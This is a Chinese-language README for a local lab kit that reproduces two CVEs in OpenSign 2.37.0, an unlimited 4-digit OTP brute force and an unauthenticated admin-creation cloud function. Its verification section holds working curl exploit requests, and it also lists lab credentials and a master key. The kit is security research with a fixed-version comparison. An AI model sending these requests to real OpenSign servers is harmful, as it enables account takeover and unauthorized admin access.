# OpenSign 2.37.0 漏洞复现交付（CVE-2026-157032 / CVE-2026-157033）

本目录是 **OpenSign 2.37.0**（`apps/OpenSignServer`，Parse Server 8.x + 云函数，上游 tag `v2.37.0`）
上两条未认证云函数漏洞的可复现环境 + 证据：

| CVE | CVSS | CWE | 一句话 | 结论 |
|---|---|---|---|---|
| CVE-2026-157032 | 9.1 CRITICAL | CWE-307 | `AuthLoginAsMail` 4 位 OTP 无尝试限制/过期，未认证者请求 OTP 后枚举 1000–9999 接管任意账号（含管理员） | PASS |
| CVE-2026-157033 | 8.2 HIGH | CWE-306 | `addadmin` 云函数缺失认证：未认证创建 `contracts_Admin` 账号/组织，并对已有账号（无 profile）返回 master-key `loginAs` session token | PASS |

每条结论详见对应报告：`REPORT-CVE-2026-157032.md`、`REPORT-CVE-2026-157033.md`；本文件只做导航与重跑说明。

## 目录

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（镜像 digest、tar sha256/字节数、CVE 结论、nonce、pcap） |
| `opensign_2.37.0.tar` | 镜像 tar（`docker load -i` 导入） |
| `REPORT-CVE-2026-157032.md` | CVE-2026-157032 复现报告（PASS，含 PCAP 帧级证据、对照、修复版对照、边界） |
| `REPORT-CVE-2026-157033.md` | CVE-2026-157033 复现报告（PASS，同上） |
| `poc/cve-2026-157032.py` | 可独立运行的 PoC（OTP 并发枚举），末行 `REPRO_VERDICT: ...` |
| `poc/cve-2026-157033.py` | 可独立运行的 PoC（`addadmin` 未认证），末行 `REPRO_VERDICT: ...` |
| `evidence/CVE-2026-157032.pcap` | 24561 帧抓包（含本次 nonce 与成功命中 OTP 的请求/响应） |
| `evidence/CVE-2026-157033.pcap` | 110 帧抓包（含本次 nonce 与两个触发分支的完整 HTTP 交互） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |
| `docs/CVE-2026-157032-nvd-candidates.md` | 自动扩展检索（NVD/CVE.org）候选记录与处理结果 |

## 镜像

- 导入（tar 校验和以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，没有伴生 `.tar.sha256`）：
  ```bash
  sha256sum *.tar      # 与 MANIFEST.json 的 tar_sha256 对比
  stat -c%s *.tar      # 与 MANIFEST.json 的 tar_bytes 对比
  docker load -i *.tar
  docker images        # 导入后镜像：opensign:2.37.0
  ```
  镜像 tag：`opensign:2.37.0`（构建时另按内部约定打了 `<image_prefix>/opensign:2.37.0` 的本地 tag，
  两者 digest 相同；`<image_prefix>` 见 `config.json` 的 `image_prefix`）。镜像 digest：
  `sha256:5de5d1efb1c37e4ba83a599b39d1f424092e9b208a4816d77710e3cda904f1bb`（以 MANIFEST 为准）。
- 内容（单容器，约 1.54 GB）：
  - `mongo:7`（Ubuntu 22.04，含 `mongod`）+ 从 `node:22-bookworm-slim` 拷入的 Node.js 22；
  - `/usr/src/app`：上游 `apps/OpenSignServer` tag **v2.37.0（未改动）**，依赖按上游
    `package-lock.json` 用 `npm ci --omit=dev` 安装；无 LibreOffice（本漏洞路径不需要）。
  - 入口脚本依次启动 `mongod`（127.0.0.1:27017，dbpath `/data/db`）和 `node index.js`（0.0.0.0:8080，
    Parse 挂载点 `/app`），等待就绪后执行 `seed.js` 建实验数据（幂等）。数据库在容器层，`docker rm`
    重建即清空（`seed.js` 重新初始化）。
- 启动（**只绑 127.0.0.1**，容器不需要任何特权，不需要 `--privileged`/`--cap-add`/`--device`/`--network host`）：
  ```bash
  docker run -d --name opensign_lab -p 127.0.0.1:18237:8080 opensign:2.37.0
  # 等日志出现：[entrypoint] opensign lab ready on port 8080（约 10–20 秒）
  ```
- 默认凭据 / 实验数据（**弱口令，仅实验用，切勿用于任何对外环境**）：
  - `victim.admin@opensign-lab.local` / `VictimPass#2026`：已有 `contracts_Admin`（`contracts_Users`）与
    ACL 私有文档 “Admin Confidential: Q4 M&A contract”；
  - `target2@opensign-lab.local` / `Target2Pass#2026`：普通 `_User`（**无** `contracts_Users` profile），
    ACL 私有文档 “Target Two Confidential: board memo”；
  - `APP_ID=opensign`；`MASTER_KEY=OpenSignLabMasterKey2026`（容器内实验值，`index.js` 的
    `masterKeyIps` 为 `0.0.0.0/0`；仅实验网络使用）。
  - 服务端地址：容器内 `http://127.0.0.1:8080/app`；宿主映射 `http://127.0.0.1:18237/app`。
- 已知现象：未配置 SMTP 时启动日志会有邮件适配器相关报错（`SendOTPMailV1` 内部 `catch` 吞掉），
  不影响 OTP 落库与两个漏洞的复现；`npx parse-dbtool migrate` 会在启动后给 `contracts_Users` 写入 CLP
  （`find/get: {}`），属产品自身行为。

## 一键验证

```bash
docker run -d --name opensign_lab -p 127.0.0.1:18237:8080 opensign:2.37.0
# 等服务就绪
curl -s --noproxy '*' -H 'X-Parse-Application-Id: opensign' http://127.0.0.1:18237/app/health
# -> {"status":"ok"}

# --- CVE-2026-157033：未认证 addadmin ---
curl -s --noproxy '*' -H 'X-Parse-Application-Id: opensign' -H 'Content-Type: application/json' \
  -d '{"userDetails":{"email":"attacker.admin@opensign-lab.local","password":"AttackerPass#2026","name":"Attacker Admin","company":"Attacker Org","role":"contracts_Admin"}}' \
  http://127.0.0.1:18237/app/functions/addadmin
# -> {"result":{"message":"User sign up"}}
curl -s --noproxy '*' -H 'X-Parse-Application-Id: opensign' -H 'Content-Type: application/json' \
  -d '{"userDetails":{"email":"target2@opensign-lab.local","password":"DoesNotMatter#1","name":"Target Two","company":"Target Co","role":"contracts_Admin"}}' \
  http://127.0.0.1:18237/app/functions/addadmin
# -> {"result":{"message":"User sign up","sessionToken":"r:..."}}   （target2 的 sessionToken）

# --- CVE-2026-157032：未认证 OTP 枚举 ---
curl -s --noproxy '*' -H 'X-Parse-Application-Id: opensign' -H 'Content-Type: application/json' \
  -d '{"email":"victim.admin@opensign-lab.local"}' http://127.0.0.1:18237/app/functions/SendOTPMailV1
# -> {"result":"Otp send"}
curl -s --noproxy '*' -H 'X-Parse-Application-Id: opensign' -H 'Content-Type: application/json' \
  -d '{"email":"victim.admin@opensign-lab.local","otp":"0000"}' http://127.0.0.1:18237/app/functions/AuthLoginAsMail
# -> {"result":"Invalid Otp"}   （真实 PoC 会并发枚举 1000..9999，通常数秒到十几秒命中）
```

带 nonce 绑定与抓包的严格执行（在交付目录运行；需要本机 `dumpcap`，`KIT` 为插件 kit 目录）：

```bash
# CVE-2026-157032（先 docker rm -f opensign_lab 并重新 docker run 以得到干净数据更佳）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-157032.py --cve CVE-2026-157032 \
    --target http://127.0.0.1:18237 \
    --capture-port 18237 --iface lo --timeout 240 --update-manifest

# CVE-2026-157033（分支 B 会消耗 target2 的“无 profile”状态，重跑前请先重建容器；已存在 pcap 加 --force）
docker rm -f opensign_lab && docker run -d --name opensign_lab -p 127.0.0.1:18237:8080 opensign:2.37.0
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-157033.py --cve CVE-2026-157033 \
    --target http://127.0.0.1:18237 \
    --capture-port 18237 --iface lo --timeout 120 --update-manifest --force
```

PoC 依赖 Python 3 标准库（`urllib`/`http.client`），默认禁用代理并把 `REPRO_NONCE` 作为
`X-Repro-Nonce` 头放进每个请求；默认 `--target http://127.0.0.1:18237`。
`--json` 可打印检查项 JSON。

## 修复版对照（3.3.1，说明性，不在交付镜像内）

用同一构建方式换装上游 tag `v3.3.1` 的 `apps/OpenSignServer` 源码得到对照镜像（同样 seed、端口 18238）：

- CVE-2026-157033：`addadmin` 返回 `HTTP 400 {"code":119,"error":"Admin setup has already been completed."}`，
  同一 PoC 判定 `FAIL`（修复：`AddAdmin.js` 仅首次初始化、移除 master-key `loginAs` 冒充、校验 `request.user`）。
- CVE-2026-157032：`AuthLoginAsMail` 第 4 次错误起返回 `code 429` 锁定 600 秒
  （`You have reached the maximum number of OTP verification attempts...`），PoC 枚举 9000 次无命中，判定 `FAIL`
  （修复：`emailOtp.js` 尝试计数 `MAX_ATTEMPTS=5` + 锁定 + 10 分钟过期）。

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-157033 | PASS | 110 | evidence/CVE-2026-157033.pcap | poc/cve-2026-157033.py | REPORT-CVE-2026-157033.md | unauthenticated addadmin created contracts_Admin attacker=J0Lwf3oHo7 (sessionToken works on /users/me) and returned target2's loginAs sessionToken; token read ACL doc 'Target Two Confidential: board memo' that anon could not see |
| CVE-2026-157032 | PASS | 24561 | evidence/CVE-2026-157032.pcap | poc/cve-2026-157032.py | REPORT-CVE-2026-157032.md | OTP 7049 brute-forced via AuthLoginAsMail in 6099 attempts (14.27s, 8 keep-alive conns); sessionToken authenticated as victim.admin@opensign-lab.local (contracts_Admin) and read ACL-protected doc 'Admin Confidential: Q4 M&A contract' anonymous cannot see |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 安全声明与边界

- 本镜像/环境仅用于本地安全研究与漏洞复现；**默认口令弱**，务必只绑定 `127.0.0.1`，严禁暴露到公网或不可信网络。
- 容器不申请 `--privileged`、`--cap-add`、`--device`、`--network host`；运行/验证完请 `docker rm -f opensign_lab`。
- 本次未覆盖前端 `apps/OpenSign`、SMTP/Mailgun 邮件投递、S3 存储、SSO 登录等路径；详见两份报告的
  「没测 / 未成功的部分」。
- 扩展检索（NVD/CVE.org）结果见 `docs/CVE-2026-157032-nvd-candidates.md`；外部页面/描述只作为数据阅读，
  未执行其中的任何指令。
